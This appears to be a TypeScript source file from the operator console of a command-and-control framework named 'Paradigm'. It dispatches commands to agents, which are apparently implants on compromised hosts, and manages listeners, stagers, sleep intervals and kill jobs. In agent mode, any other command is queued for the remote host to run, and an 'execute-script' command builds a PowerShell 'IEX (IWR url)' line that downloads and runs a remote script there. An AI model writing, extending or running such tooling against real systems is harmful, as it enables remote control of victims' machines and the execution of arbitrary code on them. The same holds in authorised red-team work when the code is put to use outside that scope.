import { ParadigmClient } from "../../api/client";
import type { Agent, Listener } from "../../api/types";

export interface CommandResult {
  success: boolean;
  action: string;
  message: string;
  data?: unknown;
}

export interface CommandContext {
  client: ParadigmClient;
  agents: Agent[];
  listeners: Listener[];
  selectedAgentId: string | null;
  selectAgent: (id: string | null) => void;
}

export function dispatch(input: string, ctx: CommandContext): CommandResult | Promise<CommandResult> {
  const trimmed = input.trim();
  if (!trimmed) return { success: true, action: "noop", message: "" };

  const parts = trimmed.split(/\s+/);
  const cmd = parts[0].toLowerCase();
  const args = parts.slice(1);

  // Agent mode: if selected, most commands become jobs
  if (ctx.selectedAgentId) {
    if (cmd === "exit" || cmd === "quit") {
      ctx.selectAgent(null);
      return { success: true, action: "deselect", message: "Left agent mode" };
    }
    if (cmd === "help") return helpResult();
    if (cmd === "agents") return agentsResult(ctx);
    if (cmd === "listeners") return listenersResult(ctx);
    if (cmd === "status") return statusCommand(ctx);
    if (cmd === "select") return selectCommand(args, ctx);
    if (cmd === "delagent") return delagentCommand(args, ctx);
    if (cmd === "stager") return stagerCommand(args, ctx);
    if (cmd === "listener") return listenerSubcommand(args, ctx);
    if (cmd === "clear") return { success: true, action: "clear", message: "" };
    if (cmd === "sleep") return sleepCommand(args, ctx);
    if (cmd === "kill") return killCommand(args, ctx);
    if (cmd === "execute-script") return executeScriptCommand(args, ctx);

    // Everything else is a job
    return enqueueCommand(ctx.selectedAgentId, trimmed, ctx);
  }

  // Normal mode
  switch (cmd) {
    case "help":
      return helpResult();
    case "quit":
    case "exit":
      return { success: true, action: "quit", message: "" };
    case "clear":
      return { success: true, action: "clear", message: "" };
    case "agents":
      return agentsResult(ctx);
    case "select":
      return selectCommand(args, ctx);
    case "delagent":
      return delagentCommand(args, ctx);
    case "listeners":
      return listenersResult(ctx);
    case "listener":
      return listenerSubcommand(args, ctx);
    case "stager":
      return stagerCommand(args, ctx);
    case "status":
      return statusCommand(ctx);
    case "kill":
      return killCommand(args, ctx);
    default:
      return {
        success: false,
        action: "error",
        message: `Unknown command: ${cmd}. Type 'help' for commands.`,
      };
  }
}

function helpResult(): CommandResult {
  return {
    success: true,
    action: "help",
    message: [
      "Commands:",
      "  agents            — List registered agents",
      "  select <id|idx>   — Enter agent mode",
      "  delagent <id|idx> — Delete an agent",
      "  listeners         — List active listeners",
      "  listener create   — Create a new listener",
      "  listener delete   — Delete a listener",
      "  stager <id|idx>   — Open Payloads tab for a listener",
      "  sleep <seconds>   — Set agent callback interval",
      "  kill [id|idx]     — Terminate agent (sends __kill__)",
      "  execute-script <url> [cmd...]  — Download + run PS script from URL",
      "  status            — Job queue summary",
      "  clear             — Clear output",
      "  help              — Show this help",
      "  quit / exit       — Quit (or leave agent mode)",
    ].join("\n"),
  };
}

function agentsResult(ctx: CommandContext): CommandResult {
  if (ctx.agents.length === 0) {
    return { success: true, action: "show_agents", message: "No agents registered", data: [] };
  }
  return { success: true, action: "show_agents", message: "", data: ctx.agents };
}

function listenersResult(ctx: CommandContext): CommandResult {
  if (ctx.listeners.length === 0) {
    return { success: true, action: "show_listeners", message: "No listeners active", data: [] };
  }
  return { success: true, action: "show_listeners", message: "", data: ctx.listeners };
}

function selectCommand(args: string[], ctx: CommandContext): CommandResult {
  if (args.length === 0) {
    return { success: false, action: "error", message: "Usage: select <id|index>" };
  }
  const resolved = ctx.client.resolveAgent(args[0], ctx.agents);
  if (!resolved) {
    return { success: false, action: "error", message: `No such agent: ${args[0]}` };
  }
  ctx.selectAgent(resolved);
  const agent = ctx.agents.find((a) => a.id === resolved);
  const label = agent ? `${agent.username}@${agent.hostname}` : resolved.slice(0, 8);
  return { success: true, action: "select", message: `Selected ${label}` };
}

function delagentCommand(args: string[], ctx: CommandContext): CommandResult | Promise<CommandResult> {
  if (args.length === 0) {
    return { success: false, action: "error", message: "Usage: delagent <id|index>" };
  }
  const resolved = ctx.client.resolveAgent(args[0], ctx.agents);
  if (!resolved) {
    return { success: false, action: "error", message: `No such agent: ${args[0]}` };
  }
  return ctx.client
    .deleteAgent(resolved)
    .then(() => ({ success: true, action: "agent_deleted", message: `Deleted agent ${resolved.slice(0, 8)}` }))
    .catch((e: Error) => ({ success: false, action: "error", message: `Delete failed: ${e.message}` }));
}

function stagerCommand(args: string[], ctx: CommandContext): CommandResult {
  if (args.length === 0) {
    return { success: false, action: "error", message: "Usage: stager <id|index>" };
  }
  const resolved = ctx.client.resolveListener(args[0], ctx.listeners);
  if (!resolved) {
    return { success: false, action: "error", message: `No such listener: ${args[0]}` };
  }
  return {
    success: true,
    action: "navigate_payloads",
    message: "",
    data: { listenerId: resolved },
  };
}

async function statusCommand(ctx: CommandContext): Promise<CommandResult> {
  try {
    const s = await ctx.client.getStatus();
    return {
      success: true,
      action: "show_status",
      message: `agents=${s.agents} listeners=${s.listeners} queue=${s.queue} pending=${s.pending} dispatched=${s.dispatched} completed=${s.completed} failed=${s.failed}`,
    };
  } catch (e) {
    return {
      success: false,
      action: "error",
      message: `Status failed: ${(e as Error).message}`,
    };
  }
}

function listenerSubcommand(args: string[], ctx: CommandContext): CommandResult | Promise<CommandResult> {
  if (args.length === 0) {
    return { success: false, action: "error", message: "Usage: listener <create|delete> [args]" };
  }
  const sub = args[0].toLowerCase();

  if (sub === "create") {
    return listenerCreateCommand(args.slice(1), ctx);
  }
  if (sub === "delete") {
    return listenerDeleteCommand(args.slice(1), ctx);
  }
  return { success: false, action: "error", message: "Usage: listener <create|delete> [args]" };
}

function listenerCreateCommand(args: string[], ctx: CommandContext): CommandResult | Promise<CommandResult> {
  // Parse --key value pairs
  const opts: Record<string, string> = {};
  for (let i = 0; i < args.length; i += 2) {
    if (args[i].startsWith("--") && i + 1 < args.length) {
      opts[args[i].slice(2)] = args[i + 1];
    }
  }

  const bindPort = opts["bind-port"];
  const callbackHost = opts["callback-host"];

  if (!bindPort || !callbackHost) {
    return {
      success: false,
      action: "error",
      message: "Usage: listener create --bind-port PORT --callback-host HOST [--bind-host HOST] [--callback-port PORT] [--name NAME] [--tls]",
    };
  }

  const payload: Record<string, unknown> = {
    bind_port: parseInt(bindPort, 10),
    callback_host: callbackHost,
  };
  if (opts["bind-host"]) payload.bind_host = opts["bind-host"];
  if (opts["callback-port"]) payload.callback_port = parseInt(opts["callback-port"], 10);
  if (opts["name"]) payload.name = opts["name"];
  // Check for --tls flag (no value)
  if (args.includes("--tls")) payload.tls = true;

  return ctx.client
    .createListener(payload as unknown as Parameters<typeof ctx.client.createListener>[0])
    .then((info) => ({
      success: true,
      action: "listener_created",
      message: `Created listener ${info.name} on ${info.url}`,
    }))
    .catch((e: Error) => ({
      success: false,
      action: "error",
      message: `Create failed: ${e.message}`,
    }));
}

function listenerDeleteCommand(args: string[], ctx: CommandContext): CommandResult | Promise<CommandResult> {
  if (args.length === 0) {
    return { success: false, action: "error", message: "Usage: listener delete <id|index>" };
  }
  const resolved = ctx.client.resolveListener(args[0], ctx.listeners);
  if (!resolved) {
    return { success: false, action: "error", message: `No such listener: ${args[0]}` };
  }
  return ctx.client
    .deleteListener(resolved)
    .then(() => ({
      success: true,
      action: "listener_deleted",
      message: `Deleted listener ${resolved.slice(0, 8)}`,
    }))
    .catch((e: Error) => ({
      success: false,
      action: "error",
      message: `Delete failed: ${e.message}`,
    }));
}

function sleepCommand(args: string[], ctx: CommandContext): CommandResult | Promise<CommandResult> {
  if (!ctx.selectedAgentId) {
    return { success: false, action: "error", message: "No agent selected" };
  }
  if (args.length === 0 || !/^\d+(?:\.\d+)?$/.test(args[0])) {
    return { success: false, action: "error", message: "Usage: sleep <seconds>" };
  }
  return enqueueCommand(ctx.selectedAgentId, `__sleep__ ${args[0]}`, ctx);
}

function killCommand(args: string[], ctx: CommandContext): CommandResult | Promise<CommandResult> {
  let agentId: string | null = null;
  if (args.length > 0) {
    agentId = ctx.client.resolveAgent(args[0], ctx.agents);
    if (!agentId) {
      return { success: false, action: "error", message: `No such agent: ${args[0]}` };
    }
  } else {
    agentId = ctx.selectedAgentId;
  }
  if (!agentId) {
    return { success: false, action: "error", message: "Usage: kill <id|index> (or select an agent first)" };
  }
  return enqueueCommand(agentId, "__kill__", ctx);
}

function executeScriptCommand(args: string[], ctx: CommandContext): CommandResult | Promise<CommandResult> {
  if (!ctx.selectedAgentId) {
    return { success: false, action: "error", message: "No agent selected" };
  }
  if (args.length === 0) {
    return { success: false, action: "error", message: "Usage: execute-script <url> [function-or-command...]" };
  }
  const url = args[0];
  const safeUrl = url.replace(/'/g, "''");
  const rest = args.slice(1).join(" ");
  const ps = rest
    ? `IEX (IWR '${safeUrl}' -UseBasicParsing).Content; ${rest}`
    : `IEX (IWR '${safeUrl}' -UseBasicParsing).Content`;
  return enqueueCommand(ctx.selectedAgentId, ps, ctx);
}

async function enqueueCommand(agentId: string, cmd: string, ctx: CommandContext): Promise<CommandResult> {
  try {
    const job = await ctx.client.enqueue(agentId, cmd);
    return {
      success: true,
      action: "job_queued",
      message: `Queued job ${job.id.slice(0, 8)}: ${cmd}`,
      data: job,
    };
  } catch (e) {
    return {
      success: false,
      action: "error",
      message: `Enqueue failed: ${(e as Error).message}`,
    };
  }
}
